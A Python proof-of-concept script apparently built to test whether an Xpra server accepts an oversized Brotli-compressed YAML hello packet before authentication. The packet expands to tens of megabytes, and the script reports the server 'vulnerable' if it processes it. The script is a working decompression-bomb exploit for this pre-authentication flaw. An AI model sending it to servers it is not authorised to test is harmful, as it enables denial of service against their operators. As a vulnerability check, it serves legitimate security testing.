#!/usr/bin/env python3
# Usage: python3 preauth-compressed-client.py HOST PORT [EXPANDED_MB]  (server must support YAML and Brotli)

import socket
import struct
import sys

import brotli


MARKER = b"preauth-compressed-packet"


def compress_hello(padding_size: int) -> bytes:
    compressor = brotli.Compressor(quality=5)
    parts = [compressor.process(b"- hello\n- encoders: [yaml]\n  protocol-version: [7]\n  request: connect_test\n"
                                b"  connect_test_request: " + MARKER + b"\n  padding: \"")]
    block = b"A" * (1024 * 1024)
    for _ in range(padding_size // len(block)):
        parts.append(compressor.process(block))
    parts.append(compressor.process(block[:padding_size % len(block)]))
    parts.append(compressor.process(b"\"\n"))
    parts.append(compressor.finish())
    return b"".join(parts)


def read_exact(sock: socket.socket, size: int) -> bytes:
    data = bytearray()
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            break
        data += chunk
    return bytes(data)


def main() -> int:
    if not 3 <= len(sys.argv) <= 4:
        print(f"Usage: {sys.argv[0]} HOST PORT [EXPANDED_MB]", file=sys.stderr)
        return 2
    host = sys.argv[1]
    port = int(sys.argv[2])
    expanded_mb = int(sys.argv[3]) if len(sys.argv) == 4 else 32
    if expanded_mb <= 0:
        raise ValueError("EXPANDED_MB must be greater than zero")

    expanded_size = expanded_mb * 1024 * 1024
    payload = compress_hello(expanded_size)
    # Xpra header: magic, YAML encoder, Brotli quality 5, main packet, payload size.
    packet = struct.pack("!BBBBL", ord("P"), 0x04, 0x40 | 5, 0, len(payload)) + payload
    print(f"Sending {len(payload):,} compressed bytes which expand to more than {expanded_size:,} bytes")

    try:
        with socket.create_connection((host, port), timeout=10) as sock:
            sock.settimeout(10)
            sock.sendall(packet)
            header = read_exact(sock, 8)
            if len(header) != 8:
                print("Server rejected the compressed pre-authentication packet")
                return 0
            magic, _flags, _compression, _index, size = struct.unpack("!BBBBL", header)
            if magic != ord("P") or size > 16 * 1024 * 1024:
                raise ValueError(f"invalid response header: {header!r}")
            response = read_exact(sock, size)
            if len(response) != size:
                print("Server disconnected while rejecting the compressed pre-authentication packet")
                return 0
            if MARKER in response:
                print("Server processed the oversized decompressed packet before authentication (vulnerable)")
                return 1
            print("Server rejected the compressed pre-authentication packet")
            return 0
    except (BrokenPipeError, ConnectionResetError) as e:
        print(f"Server rejected the compressed pre-authentication packet: {e}")
        return 0
    except socket.timeout:
        print("Timed out waiting for the server to accept or reject the packet", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
